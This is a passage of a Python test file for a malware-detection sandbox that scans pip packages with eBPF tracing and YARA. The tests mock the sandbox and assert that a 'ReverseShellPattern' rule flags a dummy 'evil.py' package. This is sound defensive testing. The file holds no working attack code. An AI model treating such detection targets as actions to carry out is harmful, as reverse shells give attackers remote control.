        "total_severity_score": 0.0,
        "has_timestamps": True,
        "event_count": 3,
    }

    yara_calls = []
    import monitor.yara as _yara_mod
    _real_yara = _yara_mod.scan_with_yara

    def _spy_yara(log_path=None, package_dir=None):
        yara_calls.append((log_path, package_dir))
        return _real_yara(log_path=log_path, package_dir=package_dir)

    con = Console(quiet=True)
    with patch("sandbox.sandbox.run_sandbox", return_value=(str(ebpf_json), parsed_ebpf)), \
         patch("monitor.yara.scan_with_yara", side_effect=_spy_yara), \
         patch("ml.detector.detect_anomaly", return_value=(False, 10.0)):
        with Progress(console=con, disable=True) as prog:
            is_mal, conf, graph_data, pdata, sigs, temps, yara_m, ng_data, lpath = perform_analysis(
                "demo", "pip", prog, con, workspace_root=str(tmp_path), engine="ebpf"
            )

    assert yara_calls == [(None, str(qdir))]
    assert any(m["rule_name"] == "ReverseShellPattern" for m in yara_m)
    assert is_mal is True  # critical/high YARA fuses to malicious
    assert ng_data["total_syscalls"] == 3
    assert ng_data["categories"] == ["proc_exec", "file_open", "net_connect"]
    assert ng_data["top_ngrams"] == [("proc_exec,file_open,net_connect", 1)]


def test_run_sandbox_ebpf_writes_matching_ebpf_qdir_sidecar(tmp_path, monkeypatch):
    """Verify run_sandbox(engine='ebpf') writes *_ebpf.qdir matching *_ebpf.json."""
    import tarfile

    monkeypatch.chdir(tmp_path)

    pkg_tar_stream = io.BytesIO()
    with tarfile.open(fileobj=pkg_tar_stream, mode="w") as tar:
        content = b"print('evil')\n"
        ti = tarfile.TarInfo(name="pkg_extracted/evil.py")
        ti.size = len(content)
        tar.addfile(ti, io.BytesIO(content))
    pkg_tar = pkg_tar_stream.getvalue()

    mock_docker_client = MagicMock()
    mock_container = MagicMock()
    mock_container.id = "c_qdir_ebpf"
    mock_container.status = "exited"
    mock_container.attrs = {"Id": "c_qdir_ebpf", "State": {"ExitCode": 0, "Pid": 1234}}
    mock_container.get_archive.return_value = ([pkg_tar], {})
    mock_docker_client.containers.run.return_value = mock_container

    with patch("docker.from_env", return_value=mock_docker_client), \
         patch("sandbox.sandbox.check_ebpf_prerequisites"), \
         patch("sandbox.sandbox.find_container_cgroup_id", return_value=777), \
         patch("sandbox.sandbox.EbpfEngine.start"), \
         patch("sandbox.sandbox.EbpfEngine.read_stream"), \
         patch("sandbox.sandbox.EbpfEngine.stop", return_value=0), \
         patch("sandbox.sandbox.EbpfEngine.get_parsed_data", return_value={"events": [{"type": "execve"}], "flags": [], "stats": {"events_decoded": 1}}):
        log_path, _ = run_sandbox("evil-pkg", target_type="pip", engine="ebpf")

    assert log_path.endswith("evil-pkg_pip_ebpf.json")
    sidecar = Path(log_path).with_suffix(".qdir")
    assert sidecar.exists()
    qdir_path = Path(sidecar.read_text(encoding="utf-8").strip())
    assert qdir_path.name == "evil-pkg_pip_ebpf"
    assert (qdir_path / "pkg_extracted" / "evil.py").is_file()

